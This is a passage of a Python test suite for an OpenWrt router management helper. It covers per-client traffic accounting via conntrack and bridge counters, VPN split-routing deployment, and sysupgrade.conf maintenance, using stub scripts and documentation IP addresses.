        (self.root / 'proc' / 'uptime').write_text('3000.00 2000.00\n')
        (wan_stats / 'rx_bytes').write_text('1000000\n')
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1000\n\ttx bytes: 100000\n\tconnected time: 10 seconds\n")
        self.run_helper('stats')

        # Window in deadband ~70% (acc_wan = 3_000_000*0.9 = 2_700_000, cli = 1_890_000 -> 70%)
        (self.root / 'proc' / 'uptime').write_text('3003.00 2000.00\n')
        (wan_stats / 'rx_bytes').write_text('4000000\n')
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1000\n\ttx bytes: 1990000\n\tconnected time: 13 seconds\n")
        self.run_helper('stats')
        self.assertTrue((self.root / 'pilot-usage-wan').read_text().startswith('ct\t'))

        # 3 normal windows >= 75% (wan +3M -> 2.7M, cli +2.3M -> ~85%) reset tier_override after window #3
        wrx = 4_000_000
        crx = 1_990_000
        up = 3003
        conn = 13
        for idx in range(3):
            up += 3; conn += 3; wrx += 3_000_000; crx += 2_300_000
            (self.root / 'proc' / 'uptime').write_text(f'{up}.00 2000.00\n')
            (wan_stats / 'rx_bytes').write_text(f'{wrx}\n')
            sta_file.write_text(f"Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1000\n\ttx bytes: {crx}\n\tconnected time: {conn} seconds\n")
            self.run_helper('stats')
            ws = (self.root / 'pilot-usage-wan').read_text().split('\t')
            if idx < 2:
                self.assertEqual(ws[0], 'ct', f'Must stay ct before 3rd >=75% window (idx={idx})')
            else:
                self.assertEqual(ws[0], '', 'Must reset tier_override after 3 normal windows >=75%')

    def test_daily_and_monthly_separate_all_and_internet_scopes(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 11:22:33:44:55:66 198.51.100.10 desk *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        (self.root / 'ip-neigh').write_text('198.51.100.10 dev br-lan lladdr 11:22:33:44:55:66 REACHABLE\n')
        (self.root / 'brctl_showmacs.txt').write_text("port no\tmac addr\t\tis local?\tageing timer\n  2\t11:22:33:44:55:66\tno\t\t   0.10\n")
        self._setup_bridge_port('lan2', 2, rx_bytes=10_000, tx_bytes=20_000)
        self.run_helper('client-usage', '11:22:33:44:55:66', 'force')

        # Accumulate +5000 rx / +1000 tx in `all` scope (E:lan2) and flush
        self.env['TEST_NOW'] = '2026-10-23T12:01:05+00:00'
        self._setup_bridge_port('lan2', 2, rx_bytes=11_000, tx_bytes=25_000)
        u_all = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66', 'force').stdout)
        self.assertEqual(u_all['scope'], 'all')
        self.assertEqual(u_all['rx_total'], 5000)
        self.assertEqual(u_all['tx_total'], 1000)

        # Switch to CT (`internet` scope) on same day via hw offload, accumulate +2000 rx / +400 tx, flush
        (self.root / 'brctl_showmacs.txt').write_text("port no\tmac addr\t\tis local?\tageing timer\n")
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@defaults[0]': 'defaults',
            'firewall.@defaults[0].flow_offloading': '1',
            'firewall.@defaults[0].flow_offloading_hw': '1',
        }))
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.10 dst=93.184.216.34 sport=50000 dport=443 packets=1 bytes=100 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=1 bytes=500 [ASSURED] id=501\n'
        )
        self.env['TEST_NOW'] = '2026-10-23T12:02:10+00:00'
        self.run_helper('client-usage', '11:22:33:44:55:66')  # switch E:lan2 -> CT (+0) & baseline CT
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.10 dst=93.184.216.34 sport=50000 dport=443 packets=2 bytes=500 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=3 bytes=2500 [ASSURED] id=501\n'
        )
        self.env['TEST_NOW'] = '2026-10-23T12:02:15+00:00'
        u_inet = json.loads(self.run_helper('client-usage', '11:22:33:44:55:66', 'force').stdout)
        self.assertEqual(u_inet['scope'], 'internet')
        self.assertEqual(u_inet['rx_total'], 2000)
        self.assertEqual(u_inet['tx_total'], 400)

        daily_lines = [l for l in (self.router / 'client-usage' / 'daily.tsv').read_text().splitlines() if l and not l.startswith('#')]
        monthly_lines = [l for l in (self.router / 'client-usage' / 'monthly.tsv').read_text().splitlines() if l and not l.startswith('#')]
        self.assertIn('20261023\t11:22:33:44:55:66\t5000\t1000', daily_lines)
        self.assertIn('20261023\t11:22:33:44:55:66\t2000\t400\tinternet', daily_lines)
        self.assertIn('202610\t11:22:33:44:55:66\t198.51.100.10\t5000\t1000', monthly_lines)
        self.assertIn('202610\t11:22:33:44:55:66\t198.51.100.10\t2000\t400\tinternet', monthly_lines)

    def test_sfe_detection_sysfs_proc_modules_and_hw_offload_priority(self):
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        self.env['USAGE_TABLE'] = '1'
        self.env['USAGE_NFT_DN'] = 'ether daddr 33:44:55:66:77:88 counter packets 10 bytes 80000 comment "vol"'
        self.env['USAGE_NFT_UP'] = 'ether saddr 33:44:55:66:77:88 counter packets 5 bytes 12000 comment "vol"'
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 33:44:55:66:77:88 198.51.100.30 tv *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        (self.root / 'ip-neigh').write_text('198.51.100.30 dev br-lan lladdr 33:44:55:66:77:88 REACHABLE\n')
        (self.root / 'conntrack.txt').write_text(
            'ipv4 2 tcp 6 100 ESTABLISHED src=198.51.100.30 dst=93.184.216.34 sport=50000 dport=443 packets=1 bytes=100 src=93.184.216.34 dst=203.0.113.2 sport=443 dport=50000 packets=2 bytes=5000 [ASSURED] id=601\n'
        )

        # 1) Detect SFE via /sys/module/shortcut_fe without PILOT_SFE_ACTIVE -> prefers netdev
        sysmod = self.root / 'sysmod'
        (sysmod / 'shortcut_fe').mkdir(parents=True)
        self.env['PILOT_SYS_MODULE'] = str(sysmod)
        u1 = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u1['source'], 'netdev')
        self.assertEqual(u1['scope'], 'all')

        # 2) Detect SFE via /proc/modules (`fast_classifier ...`) without sys/module or PILOT_SFE_ACTIVE
        shutil.rmtree(sysmod / 'shortcut_fe')
        mods = self.root / 'proc_modules'
        mods.write_text('fast_classifier 16384 0 - Live 0x00000000\n')
        self.env['PILOT_PROC_MODULES'] = str(mods)
        u2 = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u2['source'], 'netdev')

        # 3) HW offload MUST take priority BEFORE SFE (even while fast_classifier is loaded)
        self.env['PILOT_MTK_PPE'] = '1'
        u3 = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u3['source'], 'conntrack')
        self.assertEqual(u3['scope'], 'internet')

    def test_conntrack_120s_ttl_expiry_and_real_ip_o_addr_ipv6_neigh(self):
        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        self.env['PILOT_KERNEL_RELEASE'] = '6.6.15'
        self.env['PILOT_MTK_PPE'] = '1'
        ct_acct = self.root / 'ct_acct'
        ct_acct.write_text('1\n')
        self.env['PILOT_CT_ACCT_FILE'] = str(ct_acct)
        shutil.rmtree(self.root / 'sys-net' / 'phy0-ap0', ignore_errors=True)
        (self.root / 'iw_station_dump.txt').write_text('')
        leases = self.root / 'dhcp.leases'
        leases.write_text('1700000000 33:44:55:66:77:88 198.51.100.30 tv *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases)
        # Real OpenWrt `ip -o addr show dev br-lan` (router IPs must be excluded) & `ip -6 neigh show dev br-lan`
        (self.root / 'ip-addr').write_text(
            '7: br-lan    inet 192.168.1.1/24 brd 192.168.1.255 scope global br-lan\\       valid_lft forever preferred_lft forever\n'
            '7: br-lan    inet6 fd7e:64b6::1/64 scope global\\       valid_lft forever preferred_lft forever\n'
            '7: br-lan    inet6 fe80::a6a9:30ff:feb3:97c0/64 scope link proto kernel_ll \\       valid_lft forever preferred_lft forever\n'
        )
        (self.root / 'ip-neigh').write_text('198.51.100.30 lladdr 33:44:55:66:77:88 REACHABLE \n')
        (self.root / 'ip-6-neigh').write_text(
            'fd7e:64b6::30 lladdr 33:44:55:66:77:88 REACHABLE \n'
            'fe80::5648:e6ff:fef3:c396 lladdr 33:44:55:66:77:88 STALE \n'
        )
        # Flow 701: client IPv6 -> external WAN; Router flow 702 + fe80 flow 703 MUST be excluded!
        (self.root / 'conntrack.txt').write_text(
            'ipv6 10 tcp 6 100 ESTABLISHED src=fd7e:64b6::30 dst=2001:4860:4860::8888 sport=50000 dport=443 packets=1 bytes=100 src=2001:4860:4860::8888 dst=fd7e:64b6::30 sport=443 dport=50000 packets=2 bytes=500 [ASSURED] id=701\n'
            'ipv4 2 udp 17 30 src=192.168.1.1 dst=1.1.1.1 sport=5555 dport=53 packets=1 bytes=100 src=1.1.1.1 dst=192.168.1.1 sport=53 dport=5555 packets=1 bytes=999999 id=702\n'
            'ipv6 10 udp 17 30 src=fe80::5648:e6ff:fef3:c396 dst=ff02::fb sport=5353 dport=5353 packets=1 bytes=88888 src=ff02::fb dst=fe80::5648:e6ff:fef3:c396 sport=5353 dport=5353 packets=0 bytes=0 id=703\n'
        )
        self.run_helper('client-usage', '33:44:55:66:77:88')

        # Advance flow 701 (+2000 rx, +200 tx)
        self.env['TEST_NOW'] = '2026-10-23T12:00:05+00:00'
        (self.root / 'conntrack.txt').write_text(
            'ipv6 10 tcp 6 100 ESTABLISHED src=fd7e:64b6::30 dst=2001:4860:4860::8888 sport=50000 dport=443 packets=2 bytes=300 src=2001:4860:4860::8888 dst=fd7e:64b6::30 sport=443 dport=50000 packets=4 bytes=2500 [ASSURED] id=701\n'
        )
        u1 = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u1['rx_total'], 2000)
        self.assertEqual(u1['tx_total'], 200)

        # Flow 701 disappears, check at +100s (still in 120s TTL cache) -> reappears unchanged at +105s: ZERO double count
        (self.root / 'conntrack.txt').write_text('')
        self.env['TEST_NOW'] = '2026-10-23T12:01:45+00:00'
        self.run_helper('client-usage', '33:44:55:66:77:88')
        self.assertIn('701:', (self.root / 'pilot-usage-ct').read_text())

        self.env['TEST_NOW'] = '2026-10-23T12:01:50+00:00'
        (self.root / 'conntrack.txt').write_text(
            'ipv6 10 tcp 6 100 ESTABLISHED src=fd7e:64b6::30 dst=2001:4860:4860::8888 sport=50000 dport=443 packets=2 bytes=300 src=2001:4860:4860::8888 dst=fd7e:64b6::30 sport=443 dport=50000 packets=4 bytes=2500 [ASSURED] id=701\n'
        )
        u_cached = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u_cached['rx_total'], 2000)

        # Disappears and stays gone past +125s -> evicted from 120s TTL cache!
        (self.root / 'conntrack.txt').write_text('')
        self.env['TEST_NOW'] = '2026-10-23T12:03:56+00:00'
        self.run_helper('client-usage', '33:44:55:66:77:88')
        self.assertNotIn('701:', (self.root / 'pilot-usage-ct').read_text())

        # New connection reusing key after TTL eviction counts cleanly from 0 (+1200 rx, +150 tx)
        self.env['TEST_NOW'] = '2026-10-23T12:04:00+00:00'
        (self.root / 'conntrack.txt').write_text(
            'ipv6 10 tcp 6 100 ESTABLISHED src=fd7e:64b6::30 dst=2001:4860:4860::8888 sport=50000 dport=443 packets=1 bytes=150 src=2001:4860:4860::8888 dst=fd7e:64b6::30 sport=443 dport=50000 packets=2 bytes=1200 [ASSURED] id=701\n'
        )
        u_new = json.loads(self.run_helper('client-usage', '33:44:55:66:77:88').stdout)
        self.assertEqual(u_new['rx_total'], 3200)
        self.assertEqual(u_new['tx_total'], 350)

    def test_clean_router_readonly_polls_and_non_vpn_iface_do_not_deploy_scripts(self):
        self.routes.unlink(missing_ok=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.dns': '192.0.2.53',
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.ipaddr': '192.168.1.1',
            'firewall.@zone[0]': 'zone',
            'firewall.@zone[0].name': 'lan',
            'firewall.@zone[0].network': 'lan',
            'firewall.@zone[1]': 'zone',
            'firewall.@zone[1].name': 'wan',
            'firewall.@zone[1].network': 'wan',
        }))
        for cmd in ('health', 'status', 'settings', 'caps', 'devices', 'domains', 'dns'):
            self.run_helper(cmd)
        self.run_helper('iface-set', 'eth9', stdin='create=1\nproto=dhcp\n')

        forbidden = [
            self.router / 'route.sh',
            self.router / 'tunnel-routes.sh',
            self.router / 'dns-mode.sh',
            self.router / 'failover.sh',
            self.root / 'services' / 'vpnfailover',
            self.root / 'hotplug' / 'iface' / '30-pc-bypass',
            self.root / 'hotplug' / 'iface' / '31-vpnsplit',
            self.root / 'hotplug' / 'iface' / '40-vpnsplit-routes',
            self.root / 'hotplug' / 'iface' / '41-awg-restart',
            self.root / 'hotplug' / 'net' / '99-vpnsplit-routes',
            self.root / 'nftables' / '31-vpnsplit-direct.nft',
            self.root / 'nftables' / '34-pilot-vpn.nft',
        ]
        for path in forbidden:
            self.assertFalse(path.exists(), f'{path} must not be deployed by read-only polls or non-VPN iface-set')
        self.assertFalse((self.root / 'sysupgrade.conf').exists(), 'read-only polls must not create sysupgrade.conf')

    def test_sysupgrade_conf_registers_routing_paths_and_keeps_user_lines(self):
        conf = self.root / 'sysupgrade.conf'
        vpnsplit = str(self.router) + '/'
        hook = self.root / 'hotplug' / 'iface'
        bypass = hook / '30-pc-bypass'
        owned = [
            hook / '31-vpnsplit',
            hook / '40-vpnsplit-routes',
            hook / '41-awg-restart',
            self.root / 'hotplug' / 'net' / '99-vpnsplit-routes',
            self.root / 'services' / 'vpnfailover',
        ]
        foreign = str(hook / '99-user-hook')
        note = '/etc/my-notes.conf'

        # Direct mode installs dns-mode.sh only. The directory is recorded;
        # iface scripts that were not installed are not.
        self.routes.unlink(missing_ok=True)
        self.run_helper('set-mode', 'direct')
        created = '# RouterPilot paths preserved across sysupgrade\n' + vpnsplit + '\n'
        self.assertEqual(conf.read_text(), created)
        self.assertFalse(bypass.exists())
        for path in owned:
            self.assertFalse(path.exists(), path)

        before = conf.stat()
        self.run_helper('set-mode', 'direct')
        after = conf.stat()
        self.assertEqual(conf.read_text(), created)
        self.assertEqual(before.st_mtime_ns, after.st_mtime_ns)
        self.assertEqual(before.st_ino, after.st_ino)

        # An existing file keeps comments, blanks, and foreign paths, and does
        # not gain a second copy of a path that is already listed.
        conf.write_text(
            '## keep me\n'
            '# /etc/vpnsplit/\n'
            f'{vpnsplit}\n'
            f'{str(self.router)}\n'
            '\n'
            f'{note}\n'
            f'{foreign}\n'
            f'{note}\n'
        )
        conf.chmod(0o640)
        self.env['TEST_FULL'] = '1'
        self.env['PS_OUTPUT'] = '/bin/sh /etc/vpnsplit/failover.sh\n'
        (self.root / 'sys-net' / 'wg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'active').write_text('wg0\n')
        result = self.run_helper('set-mode', 'wg0')
        self.assertIn('mode=wg0\n', result.stdout)
        text = conf.read_text()
        self.assertTrue(text.startswith('## keep me\n# /etc/vpnsplit/\n'))
        self.assertIn('\n\n' + note + '\n', text)
        self.assertEqual(text.count(note + '\n'), 2)
        self.assertIn(foreign + '\n', text)
        self.assertEqual(text.count(vpnsplit + '\n'), 1)
        self.assertNotIn(str(self.router) + '\n', text.replace(vpnsplit + '\n', ''))
        for path in owned:
            self.assertTrue(path.exists(), path)
            self.assertEqual(text.count(str(path) + '\n'), 1)
        self.assertFalse(bypass.exists())
        self.assertNotIn(str(bypass), text)
        self.assertEqual(conf.stat().st_mode & 0o777, 0o640)

        stamped = conf.stat()
        self.run_helper('set-mode', 'wg0')
        again = conf.stat()
        self.assertEqual(conf.read_text(), text)
        self.assertEqual(stamped.st_mtime_ns, again.st_mtime_ns)
        self.assertEqual(stamped.st_ino, again.st_ino)
        self.assertEqual(again.st_mode & 0o777, 0o640)

    def test_sysupgrade_conf_drops_removed_script_and_keeps_foreign_lines(self):
        conf = self.root / 'sysupgrade.conf'
        bypass = self.root / 'hotplug' / 'iface' / '30-pc-bypass'
        vpnsplit = str(self.router) + '/'
        note = '/etc/my-notes.conf'
        conf.write_text(
            '## keep me\n'
            f'{note}\n'
            f'{vpnsplit}\n'
            f'{bypass}\n'
            f'{note}\n'
        )
        self.run_helper('safe-arm', '90', 'scripts', stdin='Routing scripts\n')
        on = self.run_helper('set-bypass', '192.0.2.50', 'on')
        self.assertIn('bypass=on', on.stdout)
        self.assertTrue(bypass.exists())
        merged = conf.read_text()
        self.assertEqual(merged.count(str(bypass) + '\n'), 1)
        self.assertEqual(merged.count(vpnsplit + '\n'), 1)
        self.assertEqual(merged.count(note + '\n'), 2)
        self.assertIn('## keep me\n', merged)

        self.run_helper('safe-rollback')
        self.assertFalse(bypass.exists())
        dropped = conf.read_text()
        self.assertNotIn(str(bypass), dropped)
        self.assertEqual(dropped.count(vpnsplit + '\n'), 1)
        self.assertEqual(dropped.count(note + '\n'), 2)
        self.assertIn('## keep me\n', dropped)
        self.assertTrue(dropped.startswith('## keep me\n'))

    def test_sysupgrade_conf_tracks_vendor_hook_leds_and_skips_unrelated_rollback(self):
        conf = self.root / 'sysupgrade.conf'
        vendor_hook = self.root / 'hotplug' / 'dhcp' / '40-pilot-vendor'
        leds_init = self.root / 'services' / 'pilot-leds'

        # Unrelated Safe Apply rollback (wireless) must not create or touch sysupgrade.conf.
        wifi_cfg = self.root / 'config' / 'wireless'
        wifi_cfg.parent.mkdir(parents=True, exist_ok=True)
        wifi_cfg.write_text("config wifi-device 'radio0'\n\toption channel '1'\n")
        self.run_helper('safe-arm', '60', 'wireless', stdin='Wi-Fi edit\n')
        wifi_cfg.write_text("config wifi-device 'radio0'\n\toption channel '6'\n")
        self.run_helper('safe-rollback')
        self.assertFalse(conf.exists(), 'wireless rollback must not call sync_sysupgrade_conf')

        # set-vendor-hook on/off registers and removes 40-pilot-vendor.
        self.run_helper('set-vendor-hook', 'on')
        self.assertTrue(vendor_hook.exists())
        self.assertIn(str(vendor_hook) + '\n', conf.read_text())
        self.assertEqual(list(self.root.glob('sysupgrade.conf.*')), [], 'no temp files left alongside sysupgrade.conf')

        # set-leds off creates /etc/init.d/pilot-leds and registers it.
        self.run_helper('set-leds', 'off')
        self.assertTrue(leds_init.exists())
        text = conf.read_text()
        self.assertIn(str(leds_init) + '\n', text)
        self.assertIn(str(vendor_hook) + '\n', text)

        # Unchanged sync causes zero writes to flash (/etc/sysupgrade.conf).
        before = conf.stat()
        self.run_helper('set-vendor-hook', 'on')
        after = conf.stat()
        self.assertEqual(before.st_ino, after.st_ino)
        self.assertEqual(before.st_mtime_ns, after.st_mtime_ns)
        self.assertEqual(list(self.root.glob('sysupgrade.conf.*')), [])

        # Turning vendor hook off drops only its line while preserving pilot-leds.
        self.run_helper('set-vendor-hook', 'off')
        self.assertFalse(vendor_hook.exists())
        after_off = conf.read_text()
        self.assertNotIn(str(vendor_hook), after_off)
        self.assertIn(str(leds_init) + '\n', after_off)

    def test_clean_router_vpn_creation_and_routing_deploys_on_demand_and_canonical_calls(self):
        self.routes.unlink(missing_ok=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.dns': '192.0.2.53',
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.ipaddr': '192.168.1.1',
            'firewall.cfg01': 'zone',
            'firewall.cfg01.name': 'lan',
            'firewall.cfg01.network': ['lan'],
            'firewall.cfg02': 'zone',
            'firewall.cfg02.name': 'wan',
            'firewall.cfg02.network': ['wan'],
            'dhcp.cfg01': 'dnsmasq',
            'dhcp.cfg01.noresolv': '0',
        }))
        (self.root / 'sys-net' / 'wg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'wg0' / 'tun_flags').write_text('0x100\n')
        (self.root / 'ifstatus.json').write_text(json.dumps({
            'up': True,
            'l3_device': 'eth0',
            'device': 'eth0',
            'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '192.0.2.1'}],
            'dns-server': ['192.0.2.53'],
        }))

        # 1) Create VPN interface on clean router -> deploys route.sh, tunnel-routes.sh, hotplugs, watchdog
        res_iface = self.run_helper(
            'iface-set', 'wg0',
            stdin='create=1\nproto=wireguard\n',
        )
        self.assertIn('ok', res_iface.stdout)
        for path in [
            self.router / 'route.sh',
            self.router / 'tunnel-routes.sh',
            self.router / 'failover.sh',
            self.root / 'services' / 'vpnfailover',
            self.root / 'hotplug' / 'iface' / '31-vpnsplit',
            self.root / 'hotplug' / 'iface' / '40-vpnsplit-routes',
            self.root / 'hotplug' / 'iface' / '41-awg-restart',
            self.root / 'hotplug' / 'net' / '99-vpnsplit-routes',
        ]:
            self.assertTrue(path.exists(), f'Expected on-demand file {path} after VPN creation')
        self.assertTrue((self.root / 'vpnfailover-enabled').exists())
        self.assertTrue((self.root / 'vpnfailover-started').exists())
        self.assertTrue((self.root / 'active').exists())

        # 2) Add direct domain list and direct IP list -> nft split sets created, default route via VPN
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        self.run_helper('name-put', 'myru', 'direct', stdin='yandex.ru\n#pilot-end 1\n')
        self.run_helper('zone-put', 'ruips', 'direct', stdin='198.51.100.0/24\n#pilot-end 1\n')
        self.assertTrue((self.root / 'nftables' / '31-vpnsplit-direct.nft').exists())
        self.assertTrue((self.root / 'nftables' / '34-pilot-vpn.nft').exists())
        self.assertTrue((self.root / 'dnsmasq.d' / 'pilot-name-myru.conf').exists())
        cmds_direct = (self.root / 'commands.jsonl').read_text()
        self.assertIn('["ip", ["route", "replace", "default", "dev", "wg0", "metric", "1"]]', cmds_direct)

        # 3) Reverse case: delete direct lists, add only VPN domain/prefix lists -> VPN-only split (fwmark 0x100 -> table 100, NO default dev wg0 metric 1)
        self.run_helper('name-del', 'myru')
        self.run_helper('zone-del', 'ruips')
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        self.run_helper('name-put', 'yt', 'vpn', stdin='youtube.com\n#pilot-end 1\n')
        self.run_helper('zone-put', 'vpnips', 'vpn', stdin='203.0.113.0/24\n#pilot-end 1\n')
        cmds_vpn_only = (self.root / 'commands.jsonl').read_text()
        self.assertNotIn('["ip", ["route", "replace", "default", "dev", "wg0", "metric", "1"]]', cmds_vpn_only)
        self.assertIn('["ip", ["route", "replace", "default", "dev", "wg0", "table", "100"]]', cmds_vpn_only)
        self.assertIn('["ip", ["rule", "add", "fwmark", "0x100", "table", "100", "priority", "110"]]', cmds_vpn_only)

        # 4) set-dns & set-mode deploy/run canonical dns-mode.sh (tunnel, never vpn) and never reference vpn-routes.sh
        res_dns = self.run_helper('set-dns', stdin='ru=192.0.2.53\nglobal=198.51.100.53\nredirect53=1\n')
        self.assertIn('ok', res_dns.stdout)
        self.assertTrue((self.router / 'dns-mode.sh').exists())
        self.assertEqual((self.root / 'dns-mode').read_text().strip(), 'tunnel')
        self.assertNotIn('vpn-routes.sh', (self.router / 'tunnel-routes.sh').read_text())
        self.assertNotIn('dns-mode.sh vpn', (self.router / 'failover.sh').read_text())

    def test_existing_scripts_never_overwritten_on_demand_deploy(self):
        self.bypass_file()
        sentinels = {
            self.router / 'tunnel-routes.sh': '#!/bin/sh\n# OWNER CUSTOM SENTINEL\nexit 0\n',
            self.router / 'route.sh': '#!/bin/sh\n# OWNER CUSTOM SENTINEL\nexit 0\n',
            self.router / 'dns-mode.sh': '#!/bin/sh\n# OWNER CUSTOM SENTINEL\nexit 0\n',
            self.router / 'failover.sh': '#!/bin/sh\n# OWNER CUSTOM SENTINEL\nexit 0\n',
            self.root / 'services' / 'vpnfailover': '#!/bin/sh\n# OWNER CUSTOM SENTINEL\nexit 0\n',
            self.root / 'hotplug' / 'iface' / '30-pc-bypass': '# OWNER CUSTOM SENTINEL\nBYPASS_IPS=""\n',
            self.root / 'hotplug' / 'iface' / '31-vpnsplit': '#!/bin/sh\n# OWNER CUSTOM SENTINEL\nexit 0\n',
            self.root / 'hotplug' / 'iface' / '40-vpnsplit-routes': '#!/bin/sh\n# OWNER CUSTOM SENTINEL\nexit 0\n',
            self.root / 'hotplug' / 'iface' / '41-awg-restart': '#!/bin/sh\n# OWNER CUSTOM SENTINEL\nexit 0\n',
            self.root / 'hotplug' / 'net' / '99-vpnsplit-routes': '#!/bin/sh\n# OWNER CUSTOM SENTINEL\nexit 0\n',
            self.root / 'nftables' / '31-vpnsplit-direct.nft': '# OWNER CUSTOM SENTINEL\nset direct4 { type ipv4_addr; }\n',
            self.root / 'nftables' / '34-pilot-vpn.nft': '# OWNER CUSTOM SENTINEL\nset vpn4 { type ipv4_addr; }\n',
        }
        for path, body in sentinels.items():
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(body)
            path.chmod(0o755)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.dns': '192.0.2.53',
            'dhcp.cfg01': 'dnsmasq',
        }))
        (self.root / 'sys-net' / 'wg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'wg0' / 'tun_flags').write_text('0x100\n')
        self.run_helper('iface-set', 'wg0', stdin='create=1\nproto=wireguard\n')
        self.run_helper('set-mode', 'auto')
        self.run_helper('set-dns', stdin='ru=192.0.2.53\nglobal=198.51.100.53\nredirect53=0\n')
        self.run_helper('name-put', 'ruzone', 'direct', stdin='example.ru\n#pilot-end 1\n')
        self.run_helper('set-bypass', '192.0.2.50', 'on')

        for path in sentinels:
            self.assertIn('# OWNER CUSTOM SENTINEL', path.read_text(), f'Existing file {path} must not be overwritten')

    def test_active_state_restored_when_missing_in_probe_and_set_mode(self):
        self.routes.write_text('#!/bin/sh\nexit 0\n')
        self.routes.chmod(0o755)
        (self.router / 'dns-mode.sh').write_text('#!/bin/sh\nexit 0\n')
        (self.router / 'dns-mode.sh').chmod(0o755)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wg0': 'interface',
            'network.wg0.proto': 'wireguard',
            'network.wg0.dns': '198.51.100.53',
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.wan.dns': '192.0.2.53',
        }))
        (self.root / 'sys-net' / 'wg0').mkdir(parents=True, exist_ok=True)
        (self.bin / 'wg').write_text('#!/bin/sh\n[ "$1" = show ] && [ "$3" = latest-handshakes ] && echo "peer 1792756790"\nexit 0\n')
        (self.bin / 'wg').chmod(0o755)
        self.env['PING_OK'] = '192.0.2.53 198.51.100.53'
        (self.root / 'active').unlink(missing_ok=True)

        # Missing active + live wg0 -> restored to wg0
        self.run_helper('probe')
        self.assertEqual((self.root / 'active').read_text().strip(), 'wg0')

        # Missing active + no live VPNs -> restored to direct
        shutil.rmtree(self.root / 'sys-net' / 'wg0')
        (self.root / 'active').unlink(missing_ok=True)
        self.run_helper('probe')
        self.assertEqual((self.root / 'active').read_text().strip(), 'direct')

        # Missing active + force=direct -> restored to direct even with live wg0
        (self.root / 'sys-net' / 'wg0').mkdir(parents=True, exist_ok=True)
        (self.router / 'force').write_text('direct\n')
        (self.root / 'active').unlink(missing_ok=True)
        self.run_helper('probe')
        self.assertEqual((self.root / 'active').read_text().strip(), 'direct')

    def test_script_or_dnsmasq_failures_propagate_without_ok_or_mode_output(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wg0': 'interface',
            'network.wg0.proto': 'wireguard',
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'dhcp.cfg01': 'dnsmasq',
        }))
        (self.router / 'dns.conf').write_text('RU_DNS="192.0.2.53"\nGLOBAL_DNS="198.51.100.53"\nREDIRECT_53=0\n')
        (self.router / 'dns-mode.sh').write_text('#!/bin/sh\nexit 0\n')
        (self.router / 'dns-mode.sh').chmod(0o755)

        # 1) Failing tunnel-routes.sh stops set-mode without mode=/state=
        self.routes.write_text('#!/bin/sh\necho "route broken" >&2\nexit 1\n')
        self.routes.chmod(0o755)
        res_rt = self.run_helper('set-mode', 'auto', ok=False)
        self.assertNotIn('mode=', res_rt.stdout)
        self.assertNotIn('state=', res_rt.stdout)

        # 2) Failing dns-mode.sh stops set-mode and set-dns and restores dns.conf
        self.routes.write_text('#!/bin/sh\nexit 0\n')
        self.routes.chmod(0o755)
        (self.router / 'dns-mode.sh').write_text('#!/bin/sh\necho "dns script failed" >&2\nexit 1\n')
        (self.router / 'dns-mode.sh').chmod(0o755)
        res_dm = self.run_helper('set-mode', 'auto', ok=False)
        self.assertNotIn('mode=', res_dm.stdout)
        self.assertNotIn('state=', res_dm.stdout)

        res_sdns = self.run_helper('set-dns', stdin='ru=203.0.113.53\nglobal=203.0.113.54\nredirect53=1\n', ok=False)
        self.assert_no_success(res_sdns)
        self.assertIn('192.0.2.53', (self.router / 'dns.conf').read_text())

